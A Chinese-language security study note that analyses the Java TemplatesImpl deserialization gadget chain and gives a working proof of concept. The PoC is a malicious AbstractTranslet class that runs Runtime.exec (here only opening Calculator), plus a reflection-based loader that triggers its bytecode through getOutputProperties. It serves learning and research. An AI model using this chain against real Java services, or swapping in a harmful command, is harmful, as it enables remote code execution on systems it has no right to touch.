---
title: TemplatesImpl 利用链分析
date: 2026-11-30
summary: Java 安全知识点的原理与利用链学习笔记。
category: Java 安全
tags: [Java, TemplatesImpl, 反序列化, 利用链]
---

非常重要的一条链子,因为后续很多的链子都是以这个为基础的

`TemplatesImpl`全类的名称为:`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`

在`TemplatesImpl`中,定义了一个`TransletClassLoader`,其中包含有defineClass的方法
![](/img/TemplatesImpl/Pasted%20image%2020261130154533.png)
我们从defineClass作为sink点,往上找source点.
在`defineTransletClasses`中调用了defineClass();
![](/img/TemplatesImpl/Pasted%20image%2020261130161703.png)
defineTransletClasses 先判断 `_bytecodes` 是否为 null, 然后实例化了 TransletClassLoader

之后获取 `_bytecodes.length` 作为 classCount (`_bytecodes` 是一个二维数组, 它的长度表示一共有几组字节码需要被加载)

接着遍历 `_bytecodes` 并且调用 `loader.defineClass()` 将返回值赋给 `_class` 数组

最后会判断该 Class 是否继承自 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet`, 如果条件为真, 就将 `_transletIndex` 赋为 Class 对应的索引

然后在`GetTransletInstance()`调用了newInstance()其他两个点只直接调用了这个方法,但是并没有初始化,我们需要找到这个初始化的点来进行初始化
![](/img/TemplatesImpl/Pasted%20image%2020261130161856.png)
getTransletInstance 在调用了 defineTransletClasses 之后, 先判断 `_name` 是否为 null, 然后通过 `_transletIndex` 取得 `_class` 数组中对应的 Class 对象并调用了其**无参构造方法**来实例化, 刚好符合了我们的要求
然后在往上找就找到了public方法, `newTransformer`方法,说明我们可以在外部来调用他.
![](/img/TemplatesImpl/Pasted%20image%2020261130162110.png)
再往上找的话就是这里
![](/img/TemplatesImpl/Pasted%20image%2020261130162154.png)
同样的也是public,所以我们的链子如下:
```
TemplatesImpl#getOutputProperties()
TemplatesImpl#newTransformer() 
TemplatesImpl#getTransletInstance()
TemplatesImpl#defineTransletClasses()
TransletClassLoader#defineClass()
```
所以我们先要写一个加载类,这个类必须继承`com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet`
然后因为我们要继承这个抽象类,所以要实现里面的抽象方法
![](/img/TemplatesImpl/Pasted%20image%2020261130164316.png)

包括没有实现的接口也要实现,所以加载类如下:
```java
import com.sun.org.apache.xalan.internal.xsltc.DOM;  
import com.sun.org.apache.xalan.internal.xsltc.TransletException;  
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;  
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;  
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;  
  
public class evil extends AbstractTranslet {  
    public evil() throws Exception{  
        try{  
            Runtime.getRuntime().exec("open -a Calculator");  
        }catch (Exception e){  
            e.printStackTrace();  
        }  
  
    }  
    @Override  
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {  
  
    }  
  
    @Override  
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {  
  
    }  
}
```
然后我们给他base64encode一下.
```
aW1wb3J0IGNvbS5zdW4ub3JnLmFwYWNoZS54YWxhbi5pbnRlcm5hbC54c2x0Yy5ET007CmltcG9ydCBjb20uc3VuLm9yZy5hcGFjaGUueGFsYW4uaW50ZXJuYWwueHNsdGMuVHJhbnNsZXRFeGNlcHRpb247CmltcG9ydCBjb20uc3VuLm9yZy5hcGFjaGUueGFsYW4uaW50ZXJuYWwueHNsdGMucnVudGltZS5BYnN0cmFjdFRyYW5zbGV0OwppbXBvcnQgY29tLnN1bi5vcmcuYXBhY2hlLnhtbC5pbnRlcm5hbC5kdG0uRFRNQXhpc0l0ZXJhdG9yOwppbXBvcnQgY29tLnN1bi5vcmcuYXBhY2hlLnhtbC5pbnRlcm5hbC5zZXJpYWxpemVyLlNlcmlhbGl6YXRpb25IYW5kbGVyOwoKcHVibGljIGNsYXNzIGV2aWwgZXh0ZW5kcyBBYnN0cmFjdFRyYW5zbGV0IHsKICAgIHB1YmxpYyBldmlsKCkgdGhyb3dzIEV4Y2VwdGlvbnsKICAgICAgICB0cnl7CiAgICAgICAgICAgIFJ1bnRpbWUuZ2V0UnVudGltZSgpLmV4ZWMoIm9wZW4gLWEgQ2FsY3VsYXRvciIpOwogICAgICAgIH1jYXRjaCAoRXhjZXB0aW9uIGUpewogICAgICAgICAgICBlLnByaW50U3RhY2tUcmFjZSgpOwogICAgICAgIH0KCiAgICB9CiAgICBAT3ZlcnJpZGUKICAgIHB1YmxpYyB2b2lkIHRyYW5zZm9ybShET00gZG9jdW1lbnQsIFNlcmlhbGl6YXRpb25IYW5kbGVyW10gaGFuZGxlcnMpIHRocm93cyBUcmFuc2xldEV4Y2VwdGlvbiB7CgogICAgfQoKICAgIEBPdmVycmlkZQogICAgcHVibGljIHZvaWQgdHJhbnNmb3JtKERPTSBkb2N1bWVudCwgRFRNQXhpc0l0ZXJhdG9yIGl0ZXJhdG9yLCBTZXJpYWxpemF0aW9uSGFuZGxlciBoYW5kbGVyKSB0aHJvd3MgVHJhbnNsZXRFeGNlcHRpb24gewoKICAgIH0KfQo=
```
然后写我们的主类
```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;  
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;  
  
import java.lang.reflect.Field;  
import java.util.Base64;  
import java.util.Properties;  
  
public class Demo {  
    public static void main(String[] args) throws Exception {  
        String exp = "yv66vgAAADQAJwoACAAXCgAYABkIABoKABgAGwcAHAoABQAdBwAeBwAfAQAGPGluaXQ+AQADKClWAQAEQ29kZQEAD0xpbmVOdW1iZXJUYWJsZQEADVN0YWNrTWFwVGFibGUHAB4HABwBAApFeGNlcHRpb25zAQAJdHJhbnNmb3JtAQByKExjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvRE9NO1tMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOylWBwAgAQCmKExjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvRE9NO0xjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL2R0bS9EVE1BeGlzSXRlcmF0b3I7TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEAClNvdXJjZUZpbGUBAAlldmlsLmphdmEMAAkACgcAIQwAIgAjAQASb3BlbiAtYSBDYWxjdWxhdG9yDAAkACUBABNqYXZhL2xhbmcvRXhjZXB0aW9uDAAmAAoBAARldmlsAQBAY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL3J1bnRpbWUvQWJzdHJhY3RUcmFuc2xldAEAOWNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9UcmFuc2xldEV4Y2VwdGlvbgEAEWphdmEvbGFuZy9SdW50aW1lAQAKZ2V0UnVudGltZQEAFSgpTGphdmEvbGFuZy9SdW50aW1lOwEABGV4ZWMBACcoTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvUHJvY2VzczsBAA9wcmludFN0YWNrVHJhY2UAIQAHAAgAAAAAAAMAAQAJAAoAAgALAAAAYAACAAIAAAAWKrcAAbgAAhIDtgAEV6cACEwrtgAGsQABAAQADQAQAAUAAgAMAAAAGgAGAAAACAAEAAoADQANABAACwARAAwAFQAPAA0AAAAQAAL/ABAAAQcADgABBwAPBAAQAAAABAABAAUAAQARABIAAgALAAAAGQAAAAMAAAABsQAAAAEADAAAAAYAAQAAABMAEAAAAAQAAQATAAEAEQAUAAIACwAAABkAAAAEAAAAAbEAAAABAAwAAAAGAAEAAAAYABAAAAAEAAEAEwABABUAAAACABY=";  
        byte[] code = Base64.getDecoder().decode(exp);  
        TemplatesImpl templates = new TemplatesImpl();  
        setFieldValue("_name", "evil", templates);  
        setFieldValue("_bytecodes", new byte[][]{code}, templates);  
        setFieldValue("_outputProperties", new Properties(), templates);  
        setFieldValue("_indentNumber", 0, templates);  
        setFieldValue("_tfactory", new TransformerFactoryImpl(), templates);  
        templates.getOutputProperties();  
  
    }  
    public static void setFieldValue(String name, Object value, Object obj) throws Exception{  
        Field f = obj.getClass().getDeclaredField(name);  
        f.setAccessible(true);  
        f.set(obj, value);  
    }  
}
```
![](/img/TemplatesImpl/Pasted%20image%2020261130170220.png)